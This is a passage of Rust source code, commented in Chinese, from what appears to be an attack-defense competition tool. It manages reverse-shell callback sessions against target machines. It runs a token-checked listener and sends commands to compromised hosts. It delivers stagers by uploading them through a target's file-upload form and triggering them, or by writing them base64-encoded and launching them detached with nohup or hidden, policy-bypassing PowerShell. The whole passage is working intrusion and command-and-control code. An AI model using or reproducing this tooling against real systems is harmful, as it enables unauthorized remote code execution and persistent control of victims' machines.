            schema_version: CS_SERVER_SCHEMA_VERSION,
            enabled: false,
            port: CS_DEFAULT_PORT,
            token: String::new(),
        });
        if let Some(port) = port {
            if port == 0 {
                return Err(
                    "port 不能为 0（执行件回连地址要写死口——换口 = 显式给新口）".to_string()
                );
            }
            s.port = port;
        }
        if enabled {
            if self.estop.load(Ordering::SeqCst) {
                return Err("急停冻结中——先释放急停再开回连监听".to_string());
            }
            self.ensure_match_live()?;
            if s.token.is_empty() {
                s.token = Self::gen_token();
            }
        }
        s.enabled = enabled;
        CsServerStore::save(&p.cshell_server_file(), &s)?;
        *self.cs_state_cache.lock() = None;
        Ok(json!({
            "enabled": s.enabled,
            "port": s.port,
            "token": s.token,
            "note": if enabled {
                "已登记——supervisor 下个轮询周期接管监听（实际在位以 cs_status.serving 为准）"
            } else {
                "已停登——supervisor 下个轮询周期解除监听（在册会话保留，cs_kill 逐个断）"
            },
        }))
    }

    /// 回连监听状态（cs_status 臂）：持久态 + supervisor 投影（在位口/
    /// 绑定错误）+ 会话计数 + 拒绝诊断 + 出口地址提示。读面——不受赛后闸。
    /// 状态读取失败时诊断面降级不熄火（在位口/会话/拒绝诊断照常投影，
    /// state_err 注记原因——正是最需要诊断面的时刻）。
    pub fn cs_status(&self) -> Result<Value, String> {
        let s = match self.cs_state_cached() {
            Ok(s) => s,
            Err(e) => {
                let msg = format!("回连监听状态读取失败: {e}");
                *self.cs_state_err.lock() = Some(msg);
                None
            }
        };
        let (serving, actual_port) = {
            let g = self.cs_listener.lock();
            (
                g.is_some(),
                g.as_ref()
                    .and_then(|l| l.local_addr().ok())
                    .map(|a| a.port()),
            )
        };
        let sessions = self.cs_sessions.lock().len();
        let hint = self.cs_callback_host_hint().ok();
        let bind_err = self.cs_bind_err.lock().clone();
        let state_err = self.cs_state_err.lock().clone();
        let reject_last = self.cs_reject_last.lock().clone();
        Ok(json!({
            "enabled": s.as_ref().is_some_and(|s| s.enabled),
            "serving": serving,
            "port": actual_port,
            "configured_port": s.as_ref().map(|s| s.port),
            "token": s.as_ref().map(|s| s.token.clone()).unwrap_or_default(),
            "sessions": sessions,
            "sessions_cap": CS_SESSIONS_CAP,
            // 在途握手并发数（gauge，非累计——累计面是 accepted/rejected_total；
            // 旧键名 handshakes 读作「累计握手数」的歧义已改名）。
            "handshakes_inflight": self.cs_handshakes.load(Ordering::SeqCst),
            "accepted_total": self.cs_accepted.load(Ordering::SeqCst),
            "rejected_total": self.cs_rejected.load(Ordering::SeqCst),
            "reject_last": reject_last,
            "bind_err": bind_err,
            "state_err": state_err,
            "callback_host_hint": hint,
            "protocol": "GC1 <token> <identity> | <cmd> | GC2 <exit> <len> + 输出（长度前缀帧）",
        }))
    }

    /// 在册会话清单（cs_list 臂——读面，不受急停/赛后闸）。
    pub fn cs_list(&self) -> Result<Value, String> {
        let now = now_ms();
        let items: Vec<Value> = self
            .cs_sessions
            .lock()
            .iter()
            .map(|s| s.project(now))
            .collect();
        Ok(json!({
            "count": items.len(),
            "sessions": items,
            "sessions_cap": CS_SESSIONS_CAP,
        }))
    }

    /// 等新会话入册（cs_wait 臂）：基线 = 调用时刻入册序，只认基线之后的
    /// 新会话（旧会话不算数——「这次投放是否回连」的判据）。expect_host =
    /// 对端 IP 精确匹配（多目标同时回连时点名）；超时 = matched false +
    /// 监听诊断（不猜成功）。
    pub fn cs_wait(
        &self,
        timeout_secs: Option<u64>,
        expect_host: Option<&str>,
    ) -> Result<Value, String> {
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——先释放急停再等待回连".to_string());
        }
        self.ensure_match_live()?;
        let secs = timeout_secs
            .unwrap_or(CS_WAIT_DEFAULT_SECS)
            .clamp(1, CS_WAIT_CAP_SECS);
        let expect = expect_host
            .map(str::trim)
            .filter(|h| !h.is_empty())
            .map(str::to_string);
        let baseline = self.cs_accepted.load(Ordering::SeqCst);
        let started = Instant::now();
        let deadline = started + Duration::from_secs(secs);
        loop {
            {
                let table = self.cs_sessions.lock();
                if let Some(s) = table
                    .iter()
                    .find(|s| s.seq > baseline && expect.as_deref().is_none_or(|h| s.peer_ip == h))
                {
                    return Ok(json!({
                        "matched": true,
                        "session": s.project(now_ms()),
                        "waited_ms": started.elapsed().as_millis() as u64,
                    }));
                }
            }
            if Instant::now() >= deadline {
                let status = self.cs_status().unwrap_or(Value::Null);
                // 超时面带在册快照——cs_wait 基线只认窗内新入册，回连先于等待
                // 窗到达的会话不算「新」（真实环境实测的最常见超时歧义源：投
                // 放→回连仅亚秒，操作员后布等必超时）。在册数 >0 时注记点名
                // cs_list 核对，不让操作员对着「未触发/出口不通」白白排查。
                let now = now_ms();
                let snapshot: Vec<Value> = self
                    .cs_sessions
                    .lock()
                    .iter()
                    .map(|s| s.project(now))
                    .collect();
                let in_registry = snapshot.len();
                let newest = snapshot
                    .iter()
                    .min_by_key(|s| s["age_secs"].as_u64().unwrap_or(u64::MAX))
                    .cloned();
                return Ok(json!({
                    "matched": false,
                    "waited_secs": secs,
                    "expect_host": expect,
                    "listener": {
                        "serving": status["serving"],
                        "port": status["port"],
                        "bind_err": status["bind_err"],
                        "reject_last": status["reject_last"],
                        "accepted_total": status["accepted_total"],
                    },
                    "registry": {
                        "count": in_registry,
                        "newest": newest,
                    },
                    "note": if in_registry > 0 {
                        "窗内无新会话入册——但在册会话已在场：回连可能先于等待窗到达（基线只认窗内新入册），cs_list 核对身份/对端（expect_host 在场时一并核对面过滤）"
                    } else {
                        "窗内无会话入册——执行件未触发/未落盘/出口不通/token 失配皆可能（reject_last 有值 = 到达了监听面但被拒）"
                    },
                }));
            }
            if self.estop.load(Ordering::SeqCst) {
                return Err("急停触发——等待中止".to_string());
            }
            std::thread::sleep(Duration::from_millis(CS_WAIT_POLL_MS));
        }
    }

    /// 会话内单发执行（cs_exec 臂）：下发一行命令 → 读一帧结果。同会话
    /// 串行（io 锁）；超时/传输断裂 = 会话出册（半截帧不留给下一发）。
    /// session_id 缺省 = 唯一在册会话。
    pub fn cs_exec(
        &self,
        cs_id: Option<&str>,
        cmd: &str,
        timeout_secs: Option<u64>,
    ) -> Result<Value, String> {
        if self.estop.load(Ordering::SeqCst) {
            return Err(
                "急停冻结中——先释放急停再执行（会话保留；断开走 cs_kill 不受引擎急停闸）"
                    .to_string(),
            );
        }
        self.ensure_match_live()?;
        let cmd = cmd.trim();
        if cmd.is_empty() {
            return Err("cmd 不能为空".to_string());
        }
        if cmd.chars().count() > CS_CMD_CHARS_CAP {
            return Err(format!(
                "cmd 超帽（≤{CS_CMD_CHARS_CAP} 字符——长脚本走 entry_exec/载荷通道）"
            ));
        }
        if cmd.contains('\r') || cmd.contains('\n') {
            return Err("cmd 不能含换行（控制面单行帧——多命令用 && / ; 串接）".to_string());
        }
        let secs = timeout_secs
            .unwrap_or(CS_EXEC_DEFAULT_TIMEOUT_SECS)
            .clamp(1, CS_EXEC_TIMEOUT_CAP_SECS);
        let session = self.cs_find_session(cs_id)?;
        let started = Instant::now();
        let deadline = started + Duration::from_secs(secs);
        let outcome = {
            let mut io = session.io.lock();
            cs_drain(&mut io);
            let sent = io
                .stream
                .write_all(format!("{cmd}\n").as_bytes())
                .map_err(|e| format!("下发失败: {e}"));
            let outcome = match sent {
                Ok(()) => cs_read_frame(&mut io, deadline),
                Err(e) => Err(e),
            };
            io.last_seen_ms = now_ms();
            outcome
        };
        match outcome {
            Ok(frame) => {
                session.cmds.fetch_add(1, Ordering::SeqCst);
                let (output, truncated) = cs_frame_text(&frame);
                // 会话内操作审计：连接/断开/投放之外，单发命令也入事件链
                // ——「这台靶机上执行过什么」事后可重建（行动记录页/战报/复
                // 盘面）。output = 结果文本截帽随行（CS_EXEC_OUTPUT_CAP 字符
                // ——与 flag.submitted 随 resp_body 同一口径：账本即内容面）。
                self.key_event(
                    event_type::CS_EXEC,
                    None,
                    json!({
                        "cs_id": session.cs_id,
                        "identity": session.identity,
                        "cmd": cmd,
                        "exit": frame.exit,
                        "output": output,
                        "output_bytes": frame.len,
                        "truncated": truncated,
                        "duration_ms": started.elapsed().as_millis() as u64,
                    }),
                );
                Ok(json!({
                    "cs_id": session.cs_id,
                    "cmd": cmd,
                    "exit": frame.exit,
                    "output": output,
                    "truncated": truncated,
                    "output_bytes": frame.len,
                    "duration_ms": started.elapsed().as_millis() as u64,
                }))
            }
            Err(e) => {
                self.cs_drop(&session, "transport", Some(&e));
                Err(format!(
                    "会话 {} 传输断裂（已出册——cs_wait 重新等回连）: {e}",
                    session.cs_id
                ))
            }
        }
    }

    /// 断开会话（cs_kill 臂——收尾动作，不受急停/赛后闸：停车与断链同向）。
    /// session_id 缺省 = 唯一在册会话。
    pub fn cs_kill(&self, cs_id: Option<&str>) -> Result<Value, String> {
        let session = self.cs_find_session(cs_id)?;
        let view = session.project(now_ms());
        self.cs_drop(&session, "killed", None);
        Ok(json!({ "killed": true, "session": view }))
    }

    /// 回连端点解析（渲染/投放共用）：地址 = 显式 > 当前目标路由出口提示；
    /// 口 = 显式 > 在位口/配置口/缺省口；token = 显式 > 状态文件。
    fn cs_endpoint(
        &self,
        callback_host: Option<&str>,
        callback_port: Option<u16>,
        token: Option<&str>,
    ) -> Result<CsEndpoint, String> {
        let state = self.cs_state_cached()?;
        let host = match callback_host.map(str::trim).filter(|h| !h.is_empty()) {
            Some(h) => cs_validate_host(h)?,
            None => self.cs_callback_host_hint()?,
        };
        let port = match callback_port {
            Some(0) => return Err("callback_port 不能为 0".to_string()),
            Some(p) => p,
            None => self
                .cs_serving_port()
                .or_else(|| state.as_ref().map(|s| s.port))
                .unwrap_or(CS_DEFAULT_PORT),
        };
        let token = match token.map(str::trim).filter(|t| !t.is_empty()) {
            Some(t) => cs_validate_token(t)?,
            None => state
                .as_ref()
                .map(|s| s.token.clone())
                .filter(|t| !t.is_empty())
                .ok_or_else(|| {
                    "回连 token 未生成——先 cs_listen enabled=true（或显式传 token）".to_string()
                })?,
        };
        Ok(CsEndpoint { host, port, token })
    }

    /// 出口地址提示（执行件回连到「操作机哪个地址」）：对当前目标 host 做
    /// UDP 路由探测（connect 不发包）取本机出口 IP——目标不在同网段/
    /// host 是域名时不猜，显式传 callback_host。
    fn cs_callback_host_hint(&self) -> Result<String, String> {
        let host = self.resolve_target_anchor(None)?.1.host;
        let ip = cs_host_ip(&host)
            .ok_or_else(|| format!("当前目标 host 非字面 IP（{host}）——显式传 callback_host"))?;
        let sock = std::net::UdpSocket::bind(("0.0.0.0", 0))
            .map_err(|e| format!("本机出口地址探测失败: {e}"))?;
        sock.connect((ip, 9))
            .map_err(|e| format!("出口路由探测失败: {e}"))?;
        let local = sock
            .local_addr()
            .map_err(|e| format!("出口地址读取失败: {e}"))?
            .ip();
        if local.is_unspecified() {
            return Err("出口地址未定（无路由）——显式传 callback_host".to_string());
        }
        Ok(local.to_string())
    }

    /// cs_launch 前置：监听必须在位（执行件回连到没人听的口 = 白投）。
    /// 欲态已登记时给 supervisor 一个接管窗；未启用/绑定失败/窗内未接管
    /// = 诚实拒不盲投。
    fn cs_ensure_serving(&self) -> Result<u16, String> {
        let deadline = Instant::now() + Duration::from_millis(CS_SERVE_WAIT_MS);
        loop {
            if let Some(port) = self.cs_serving_port() {
                return Ok(port);
            }
            let state = self.cs_state_cached()?;
            if !state.is_some_and(|s| s.enabled) {
                return Err("回连监听未启用——先 cs_listen enabled=true 再投放".to_string());
            }
            if let Some(err) = self.cs_bind_err.lock().clone() {
                return Err(format!("回连监听绑定失败（cs_status 看明细）: {err}"));
            }
            if Instant::now() >= deadline {
                return Err(
                    "回连监听未在位（supervisor 尚未接管——稍后重试，cs_status.serving 确认）"
                        .to_string(),
                );
            }
            std::thread::sleep(Duration::from_millis(50));
        }
    }

    /// 读语言包回连执行件模板（缺席 = 诚实拒 + 在册清单指路）。
    fn cs_load_template(&self, lang: &str) -> Result<String, String> {
        crate::native_plugin::validate_bare_name(lang).map_err(|e| format!("lang 非法: {e}"))?;
        let cfg = self.require_config_dir()?;
        let root = cfg.join("language");
        let tmpl = root.join(lang).join(CS_TEMPLATE_FILE);
        if !tmpl.is_file() {
            let langs: Vec<String> = match std::fs::read_dir(&root) {
                Ok(rd) => {
                    let mut v: Vec<String> = rd
                        .filter_map(|e| e.ok())
                        .filter(|e| e.path().join(CS_TEMPLATE_FILE).is_file())
                        .map(|e| e.file_name().to_string_lossy().to_string())
                        .collect();
                    v.sort();
                    v
                }
                Err(_) => Vec::new(),
            };
            return Err(format!(
                "语言包 {lang} 回连执行件模板缺席（{CS_TEMPLATE_FILE}）——在册: {}",
                if langs.is_empty() {
                    "无".to_string()
                } else {
                    langs.join("/")
                }
            ));
        }
        std::fs::read_to_string(&tmpl).map_err(|e| format!("cs.tmpl 读取失败: {e}"))
    }

    /// 回连执行件渲染（cs_render 臂——零投放：产出执行件文本供自定义投送
    /// 或外部监听面；不要求监听在位）。读面——不受急停/赛后闸。
    pub fn cs_render(
        &self,
        lang: &str,
        callback_host: Option<&str>,
        callback_port: Option<u16>,
        token: Option<&str>,
    ) -> Result<Value, String> {
        let ep = self.cs_endpoint(callback_host, callback_port, token)?;
        let lang = lang.trim();
        let (ext, modes) = cs_lang_info(lang).ok_or_else(|| {
            format!(
                "语言包 {lang} 无回连执行件投放形态——在册: {}",
                model::CS_LANG_LAUNCH
                    .iter()
                    .map(|e| e.0)
                    .collect::<Vec<_>>()
                    .join("/")
            )
        })?;
        let tmpl = self.cs_load_template(lang)?;
        let stager = cs_render_template(&tmpl, &ep.host, ep.port, &ep.token)?;
        Ok(json!({
            "lang": lang,
            "ext": ext,
            "modes": modes,
            "callback": ep.addr(),
            "stager": stager,
            "stager_chars": stager.chars().count(),
            "note": "执行件文本——自定义投送（粘贴进表单/写进文件）或对接外部监听面；自动投放走 cs_launch",
        }))
    }

    /// 回连执行件投放（cs_launch 臂）：语言包 cs.tmpl 渲染 → 按在场参数
    /// 定形态——url = http-drop（上传面投送 + 触发）/ entry_id + path =
    /// exec-drop（执行通道写入 + 脱管拉起）。急停/赛后闸罩（打向远端的
    /// 主动行为）；监听必须先在位。
    pub fn cs_launch(&self, spec: CsLaunchSpec<'_>) -> Result<Value, String> {
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——先释放急停再投放".to_string());
        }
        self.ensure_match_live()?;
        let lang = spec.lang.trim();
        let (ext, modes) = cs_lang_info(lang).ok_or_else(|| {
            format!(
                "语言包 {lang} 无回连执行件投放形态——在册: {}",
                model::CS_LANG_LAUNCH
                    .iter()
                    .map(|e| e.0)
                    .collect::<Vec<_>>()
                    .join("/")
            )
        })?;
        let has_url = spec.url.is_some_and(|u| !u.trim().is_empty());
        let has_exec = spec.entry_id.is_some_and(|e| !e.trim().is_empty())
            || spec.path.is_some_and(|p| !p.trim().is_empty());
        let mode = match (has_url, has_exec) {
            (true, false) => cs_launch_mode::HTTP_DROP,
            (false, true) => cs_launch_mode::EXEC_DROP,
            (true, true) => {
                return Err(
                    "url 与 entry_id/path 互斥——一次只按一种形态投放（http-drop 传 url；exec-drop 传 entry_id + path）"
                        .to_string(),
                );
            }
            (false, false) => {
                return Err(
                    "投放形态未定——http-drop 传 url（上传面地址）；exec-drop 传 entry_id + path（目标侧落盘路径）"
                        .to_string(),
                );
            }
        };
        if !modes.contains(&mode) {
            return Err(format!(
                "语言包 {lang} 不支持 {mode} 投放（支持: {}）",
                modes.join("/")
            ));
        }
        self.cs_ensure_serving()?;
        let ep = self.cs_endpoint(spec.callback_host, spec.callback_port, spec.token)?;
        let tmpl = self.cs_load_template(lang)?;
        let stager = cs_render_template(&tmpl, &ep.host, ep.port, &ep.token)?;
        match mode {
            cs_launch_mode::EXEC_DROP => self.cs_launch_exec(&ep, lang, &stager, &spec),
            _ => self.cs_launch_http(&ep, lang, &stager, ext, &spec),
        }
    }

    /// http-drop：multipart 投送到上传面 → GET 触发。触发地址三级取定：
    /// 显式 trigger_url > 上传面回显里的落盘相对路径 > 同目录 + 文件名
    /// 推导（回显是文件系统绝对路径时不采信——Web 可达地址须显式给）。
    /// 上传面回码 ≥400 不触发；会话是否建立以 cs_wait 为准（本臂不替它
    /// 下结论）。
    fn cs_launch_http(
        &self,
        ep: &CsEndpoint,
        lang: &str,
        stager: &str,
        ext: &str,
        spec: &CsLaunchSpec<'_>,
    ) -> Result<Value, String> {
        let upload_url = cs_text(spec.url, "url", CS_HTTP_URL_CHARS_CAP)?;
        let lower = upload_url.to_ascii_lowercase();
        if !(lower.starts_with("http://") || lower.starts_with("https://")) {
            return Err("url 必须是 http(s) 上传面地址".to_string());
        }
        if upload_url
            .chars()
            .any(|c| c.is_whitespace() || matches!(c, '"' | '\'' | '\\'))
        {
            return Err("url 含非法字符（空白/引号/反斜杠）".to_string());
        }
        let field = match spec.field {
            Some(f) => cs_validate_field(f)?,
            None => "f".to_string(),
        };
        let filename = match spec.filename {
            Some(f) => cs_validate_filename(f)?,
            None => format!("gc_{}{ext}", &model::md5_hex(stager.as_bytes())[..8]),
        };
        let boundary = "----gouchenboundary";
        let body = format!(
            "--{boundary}\r\nContent-Disposition: form-data; name=\"{field}\"; filename=\"{filename}\"\r\nContent-Type: application/octet-stream\r\n\r\n{stager}\r\n--{boundary}--\r\n"
        );
        let mut headers = BTreeMap::new();
        headers.insert(
            "Content-Type".to_string(),
            format!("multipart/form-data; boundary={boundary}"),
        );
        let up = http_client::execute(
            "POST",
            &upload_url,
            &headers,
            Some(&body),
            http_client::CONNECT_TIMEOUT_MS,
            CS_HTTP_TOTAL_MS,
        )
        .map_err(|e| format!("投送请求传输失败（执行件未送达——上传面可达性/超时现场复核）: {e}"))?;
        let mut notes = Vec::new();
        let (trigger_url, trigger_source) =
            match spec.trigger_url.map(str::trim).filter(|s| !s.is_empty()) {
                Some(t) => (
                    cs_text(Some(t), "trigger_url", CS_HTTP_URL_CHARS_CAP)?,
                    "explicit",
                ),
                None => {
                    let base = cs_upload_dir(&upload_url);
                    match cs_trigger_from_echo(&up.body, &filename) {
                        Some(rel) => (format!("{base}{rel}"), "echo"),
                        None => (format!("{base}{filename}"), "derived"),
                    }
                }
            };
        let mut trigger = json!({ "skipped": true });
        if up.code >= 400 {
            notes.push(format!(
                "上传面回码 {}——未触发（执行件多半未落盘）",
                up.code
            ));
        } else {
            match http_client::execute(
                "GET",
                &trigger_url,
                &BTreeMap::new(),
                None,
                http_client::CONNECT_TIMEOUT_MS,
                CS_HTTP_TOTAL_MS,
            ) {
                Ok(r) => {
                    let ack = r.body.trim_start().starts_with("GCOK");
                    trigger = json!({
                        "requested": true,
                        "code": r.code,
                        "latency_ms": r.latency_ms,
                        "body": cs_preview(&r.body),
                        "stager_ack": ack,
                    });
                    if !ack {
                        notes.push(
                            "触发响应非执行件确认体（GCOK）——多半是上传面 404/容器未解析（看 body）"
                                .to_string(),
                        );
                    }
                }
                Err(e) => {
                    notes.push(format!(
                        "触发请求传输失败: {e}（执行件可能仍在回连——以 cs_wait 为准）"
                    ));
                    trigger = json!({ "requested": true, "error": e });
                }
            }
        }
        if trigger_source == "derived" {
            notes.push(
                "触发地址按「上传面同目录 + 文件名」推导——上传面另有落盘目录时显式传 trigger_url"
                    .to_string(),
            );
        }
        notes.push("会话是否建立以 cs_wait 为准（执行件回连是异步的）".to_string());
        self.key_event(
            event_type::CS_LAUNCHED,
            None,
            json!({
                "mode": cs_launch_mode::HTTP_DROP,
                "lang": lang,
                "upload_url": upload_url,
                "filename": filename,
                "trigger_url": trigger_url,
                "callback": ep.addr(),
            }),
        );
        Ok(json!({
            "mode": cs_launch_mode::HTTP_DROP,
            "lang": lang,
            "callback": ep.addr(),
            "stager_chars": stager.chars().count(),
            "upload": {
                "url": upload_url,
                "field": field,
                "filename": filename,
                "code": up.code,
                "latency_ms": up.latency_ms,
                "body": cs_preview(&up.body),
            },
            "trigger": {
                "url": trigger_url,
                "source": trigger_source,
                "result": trigger,
            },
            "next": "cs_wait（等回连入册）→ cs_exec（下发命令）→ cs_kill（收尾断开）",
            "notes": notes,
        }))
    }

    /// exec-drop：解释器预检 → 执行通道 base64 写入 → 读回探活 → 后台脱管
    /// 拉起。预检/探活不过 = 不拉起（不盲发拉起命令——精确诊断换语言包/
    /// 改路径）；拉起后执行件即落目标侧盘，收尾经 entry_exec 删除。
    fn cs_launch_exec(
        &self,
        ep: &CsEndpoint,
        lang: &str,
        stager: &str,
        spec: &CsLaunchSpec<'_>,
    ) -> Result<Value, String> {
        let entry_id = cs_text(spec.entry_id, "entry_id", 128)?;
        let path = cs_text(spec.path, "path", 256)?;
        if path.chars().any(|c| matches!(c, '\'' | '"' | '\r' | '\n')) {
            return Err("path 不能含引号/换行（写入命令引号包裹——形态不支持）".to_string());
        }
        let shell = spec.shell.unwrap_or(BD_SHELL_SH);
        if !BD_SHELLS.contains(&shell) {
            return Err(format!(
                "未知 shell: {shell}（允许 sh|cmd——目标侧命令解释器）"
            ));
        }
        use base64::Engine as _;
        let b64 = base64::engine::general_purpose::STANDARD.encode(stager.as_bytes());
        let (write_cmd, probe_cmd) = Self::exec_write_probe_cmds(&b64, &path, shell);
        let (interp_cmd, launch_cmd) = Self::cs_launch_cmds(lang, &path, shell)?;
        for (name, c) in [
            ("解释器预检", &interp_cmd),
            ("写入", &write_cmd),
            ("读回探活", &probe_cmd),
            ("拉起", &launch_cmd),
        ] {
            if c.chars().count() > EXEC_CMD_CHARS_CAP {
                return Err(format!(
                    "{name}命令超帽（≤{EXEC_CMD_CHARS_CAP} 字符，现 {}）——执行件过大",
                    c.chars().count()
                ));
            }
        }
        let entry_out = |v: &Value| -> String {
            v.get("output")
                .and_then(|o| o.as_str())
                .unwrap_or_default()
                .trim()
                .to_string()
        };
        // 1) 解释器预检。
        let ic = self.entry_exec(&entry_id, &interp_cmd, spec.timeout_secs, None)?;
        let interp_out = entry_out(&ic);
        if !interp_out.contains(CS_INTERP_OK) {
            return Err(format!(
                "目标侧无 {lang} 回连执行件解释器（预检回显: {}）——换语言包",
                interp_out.chars().take(80).collect::<String>()
            ));
        }
        // 2) 写入 + 3) 读回探活（HTTP 收到响应 ≠ 落盘成功——读回比对才算数）。
        let w = self.entry_exec(&entry_id, &write_cmd, spec.timeout_secs, None)?;
        let wcode = w.get("code").and_then(|v| v.as_u64());
        let pr = self
            .entry_exec(&entry_id, &probe_cmd, spec.timeout_secs, None)
            .map_err(|e| format!("执行件读回探活执行失败——未拉起: {e}"))?;
        let pout = entry_out(&pr);
        let expect = Self::probe_expect_prefix(&b64); // BUG-20261216-006：钳位防微小执行件切片越界（同 bd_deploy 位点）
        if !pout.starts_with(expect) {
            return Err(format!(
                "执行件写入探活未命中——未拉起（写失败/路径错/权限/入口输出形态皆可能；写入回码 {wcode:?}，读回: {}）",
                pout.chars().take(64).collect::<String>()
            ));
        }
        // 4) 后台脱管拉起。
        let launch = match self.entry_exec(&entry_id, &launch_cmd, spec.timeout_secs, None) {
            Ok(v) => json!({
                "code": v.get("code").and_then(|c| c.as_u64()),
                "latency_ms": v.get("latency_ms").and_then(|c| c.as_u64()),
                "output": v.get("output").and_then(|o| o.as_str()).map(cs_preview),
            }),
            Err(e) => {
                return Err(format!(
                    "拉起命令执行失败（执行件已落盘 {path}——收尾请经 entry_exec 删除）: {e}"
                ));
            }
        };
        self.key_event(
            event_type::CS_LAUNCHED,
            None,
            json!({
                "mode": cs_launch_mode::EXEC_DROP,
                "lang": lang,
                "entry_id": entry_id,
                "path": path,
                "shell": shell,
                "callback": ep.addr(),
            }),
        );
        Ok(json!({
            "mode": cs_launch_mode::EXEC_DROP,
            "lang": lang,
            "callback": ep.addr(),
            "entry_id": entry_id,
            "path": path,
            "shell": shell,
            "stager_chars": stager.chars().count(),
            "interp_ok": true,
            "write_code": wcode,
            "probe_ok": true,
            "launch": launch,
            "next": "cs_wait（等回连入册）→ cs_exec（下发命令）→ cs_kill（收尾断开）",
            "notes": [
                format!("收尾：经 entry_exec 删除目标侧执行件（sh: rm -f '{path}'）"),
                "会话是否建立以 cs_wait 为准（拉起回码 0 ≠ 回连成功——出口不通/token 失配以 cs_status.reject_last 定位）",
            ],
        }))
    }

    /// exec-drop 命令对（解释器预检 + 脱管拉起；双壳形态——目标侧命令
    /// 解释器决定命令文本）。sh 壳：`nohup <解释器> '<path>' &`（三流重定向
    /// ——不继承 Web 进程管道，请求即回）；cmd 壳：`Start-Process` 脚本走
    /// `-EncodedCommand`（外层命令行零引号——过 cmd.exe/Web 壳引号剥食
    /// 不变形，路径带空格也稳）。
    pub(crate) fn cs_launch_cmds(
        lang: &str,
        path: &str,
        shell: &str,
    ) -> Result<(String, String), String> {
        if shell == BD_SHELL_CMD {
            let (exe, args) = match lang {
                "powershell" => (
                    "powershell",
                    format!(
                        "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File \"{path}\""
                    ),
                ),
                "python" | "node" | "php" => (lang, format!("\"{path}\"")),
                other => {
                    return Err(format!(
                        "cmd 壳下无 {other} 回连执行件拉起形态（本语言包只支持 sh 壳投放）"
                    ));
                }
            };
            let script = format!(
                "Start-Process -WindowStyle Hidden -FilePath '{exe}' -ArgumentList '{args}'"
            );
            use base64::Engine as _;
            let enc = base64::engine::general_purpose::STANDARD.encode(
                script
                    .encode_utf16()
                    .flat_map(|u| u.to_le_bytes())
                    .collect::<Vec<u8>>(),
            );
            Ok((
                "where powershell >nul 2>&1 && echo GCSH_OK".to_string(),
                format!("powershell -NoProfile -WindowStyle Hidden -EncodedCommand {enc}"),
            ))
        } else {
            let interp = match lang {
                "bash" => "bash",
                "python" => "$(command -v python3 || command -v python)",
                "node" => "node",
                "php" => "php",
                "powershell" => "pwsh",
                other => {
                    return Err(format!(
                        "sh 壳下无 {other} 回连执行件拉起形态（本语言包只支持 cmd 壳投放）"
                    ));
                }
            };
            Ok((
                format!("command -v {interp} >/dev/null 2>&1 && echo {CS_INTERP_OK}"),
                format!("nohup {interp} '{path}' >/dev/null 2>&1 </dev/null &"),
            ))
        }
    }
}
